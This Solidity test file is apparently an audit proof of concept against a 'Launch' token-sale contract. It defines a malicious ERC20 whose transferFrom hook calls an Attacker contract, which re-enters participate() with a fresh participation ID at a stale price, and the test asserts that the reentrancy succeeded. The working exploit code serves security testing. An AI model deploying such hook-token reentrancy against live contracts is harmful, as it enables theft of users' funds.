// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract HookToken_31_L07_r2 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    address public attacker;
    bool public attacking;

    constructor(address a) { attacker = a; }

    function mint(address to, uint256 amt) external { balanceOf[to] += amt; }
    function approve(address s, uint256 a) external returns (bool) { allowance[msg.sender][s] = a; return true; }
    function totalSupply() external pure returns (uint256) { return 1e30; }
    function decimals() external pure returns (uint8) { return 18; }
    function transfer(address to, uint256 a) external returns (bool) {
        balanceOf[msg.sender] -= a; balanceOf[to] += a; return true;
    }

    function transferFrom(address from, address to, uint256 a) external returns (bool) {
        allowance[from][msg.sender] -= a;
        balanceOf[from] -= a;
        balanceOf[to] += a;
        // reentrancy hook: attacker tries to re-enter participate mid-transfer
        if (!attacking) {
            attacking = true;
            Attacker_31_L07_r2(attacker).reenter();
            attacking = false;
        }
        return true;
    }
}

interface ILaunch_31_L07_r2 {
    function participate(ParticipationRequest calldata request, bytes calldata signature) external;
}

contract Attacker_31_L07_r2 {
    Launch public launch;
    HookToken_31_L07_r2 public token;
    ParticipationRequest public req;
    bytes public sig;
    uint256 public reentryResult; // 1 = reentrant participate succeeded

    constructor(Launch l, HookToken_31_L07_r2 t) { launch = l; token = t; }

    function setPayload(ParticipationRequest calldata r, bytes calldata s) external {
        req = r; sig = s;
    }

    function attack() external {
        token.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
    }

    function reenter() external {
        // second participation with a fresh participationId at the same stale price
        ParticipationRequest memory r = req;
        r.launchParticipationId = bytes32("reenter-part-id-0000000000000001");
        (bool ok,) = address(launch).call(abi.encodeWithSelector(ILaunch_31_L07_r2.participate.selector, r, sig));
        if (ok) reentryResult = 1;
    }
}

contract Exploit_31_L07_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        // attacker deploys hook token and gets it enabled as a launch currency (manager action, normal setup)
        vm.startPrank(attacker1);
        HookToken_31_L07_r2 hookToken = new HookToken_31_L07_r2(address(this));
        hookToken.mint(attacker1, 1_000_000e18);
        vm.stopPrank();

        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(hookToken),
            CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true})
        );

        // build participation request paid in the hook token
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: "attacker-part-id-00000000000001",
            userId: "attacker-user-id-0000000000000001",
            userAddress: attacker1,
            tokenAmount: 1000e18,
            currency: address(hookToken),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));

        Attacker_31_L07_r2 atk = new Attacker_31_L07_r2(launch, hookToken);
        atk.setPayload(r, sig);
        hookToken.mint(address(atk), 1_000_000e18);

        _attacker(attacker1);
        _attacker(address(atk));
        _measureToken(address(hookToken));

        vm.prank(attacker1);
        atk.attack();

        // If reentrancy succeeded, the reentrant participation got registered
        ParticipationInfo memory info =
            launch.getParticipationInfo(bytes32("reenter-part-id-0000000000000001"));
        assertTrue(info.tokenAmount > 0, "reentrant participation did not register");
        assertTrue(atk.reentryResult() == 1, "reentrant participate call failed (nonReentrant held)");
    }
}
